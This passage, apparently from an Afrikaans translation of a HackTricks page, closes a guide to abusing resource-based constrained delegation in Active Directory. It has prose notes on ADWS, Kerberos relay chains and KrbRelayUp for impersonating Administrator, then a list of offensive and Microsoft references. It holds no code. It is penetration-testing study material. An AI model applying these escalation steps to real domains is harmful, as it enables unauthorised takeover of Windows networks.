## <span class="translation-source-anchor" id="notes-relays-and-alternatives"></span>Notas, relays en alternatiewe

- Jy kan die RBCD-SD ook oor AD Web Services (ADWS) skryf as LDAP gefiltreer word. Sien:


{{#ref}}
adws-enumeration.md
{{#endref}}

- Kerberos-relaykettings eindig dikwels in RBCD om plaaslike SYSTEM in een stap te verkry. Sien praktiese voorbeelde van begin tot einde:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

- As LDAP-ondertekening/kanaalbinding **gedeaktiveer** is en jy ’n masjienrekening kan skep, kan nutsmiddels soos **KrbRelayUp** ’n afgedwonge Kerberos-verifikasie na LDAP relay, `msDS-AllowedToActOnBehalfOfOtherIdentity` vir jou masjienrekening op die teikenrekenaarobjek instel, en onmiddellik **Administrator** via S4U vanaf ’n afgeleë gasheer naboots.<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Die hond swaai: Misbruik van hulpbron-gebaseerde beperkte delegering om Active Directory aan te val](https://eladshamir.com/2019/01/28/Wagging-the-Dog.html)
- [2] [’n Verdere woord oor delegering – harmj0y](https://blog.harmj0y.net/redteaming/another-word-on-delegation/)
- [3] [Kerberos-hulpbron-gebaseerde beperkte delegering: Oorname van rekenaarobjek](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/resource-based-constrained-delegation-ad-computer-object-take-over-and-privilged-code-execution#modifying-target-computers-ad-object)
- [4] [Netwrix – Misbruik van hulpbron-gebaseerde beperkte delegering](https://netwrix.com/en/resources/blog/resource-based-constrained-delegation-abuse/)
- [5] [Kerberosity Killed the Domain: ’n Oorsig van Aanvallende Kerberos](https://posts.specterops.io/kerberosity-killed-the-domain-an-offensive-kerberos-overview-eb04b1402c61)
- [6] [Impacket rbcd.py (amptelik)](https://github.com/fortra/impacket/blob/master/examples/rbcd.py)
- [7] [Vinnige Linux-cheat sheet met onlangse sintaksis](https://tldrbins.github.io/rbcd/)
- [8] [0xdf – HTB Bruno (LDAP-ondertekening afgeskakel → Kerberos-relay na RBCD)](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [9] [Synacktiv - Verkenning van RBCD tussen domeine en woude](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd.html)
- [10] [Synacktiv - Verkenning van RBCD tussen domeine en woude: deel 2](https://www.synacktiv.com/en/publications/exploring-cross-domain-cross-forest-rbcd-part-2.html)
- [11] [Synacktiv Impacket-tak - cross_forest_rbcd](https://github.com/synacktiv/impacket/tree/cross_forest_rbcd)
- [12] [Microsoft Learn - Oorsig van Kerberos-beperkte delegering](https://learn.microsoft.com/en-us/windows-server/security/kerberos/kerberos-constrained-delegation-overview)
- [13] [Microsoft Open Specifications - S4U2Self tussen domeine](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/f35b6902-6f5e-4cd0-be64-c50bbaaf54a5)
- [14] [Microsoft Oop Spesifikasies - SamrChangePasswordUser](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-samr/9699d8ca-e1a4-433c-a8c3-d7bebeb01476)
- [15] [Microsoft Learn - Bespeur en herstel RC4-gebruik in Kerberos](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)
- [16] [Microsoft Open Specifications – Besonderhede oor S4U2Proxy](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/bde93b0e-f3c9-4ddf-9cd5-e9c237331c90)
- [17] [James Forshaw - Misbruik van RBCD met ’n gewone gebruikersrekening](https://www.tiraniddo.dev/2022/05/exploiting-rbcd-using-normal-user.html)
- [18] [Hunter Wade - Misbruik van beperkte delegering sonder protokol-oorgang teen SPN-lose rekeninge](https://hunio.org/security/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts/)
- [19] [Sprocket Security - Misbruik van beperkte delegering sonder protokol-oorgang teen SPN-lose rekeninge](https://www.sprocketsecurity.com/blog/abusing-constrained-delegation-without-protocol-transition-against-spn-less-accounts)
- [20] [Impacket PR #2324 - S4U2Proxy met U2U](https://github.com/fortra/impacket/pull/2324)
- [21] [Microsoft MS-SFU - Gebruik van ServicesAllowedToSendForwardedTicketsTo](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-sfu/6d76bf10-3c48-4e14-9992-df1bd456455e)
- [22] [Microsoft Learn - Aktiveer Kerberos-gebeurtenisregistrasie](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/enable-kerberos-event-logging)


{{#include ../../banners/hacktricks-training.md}}
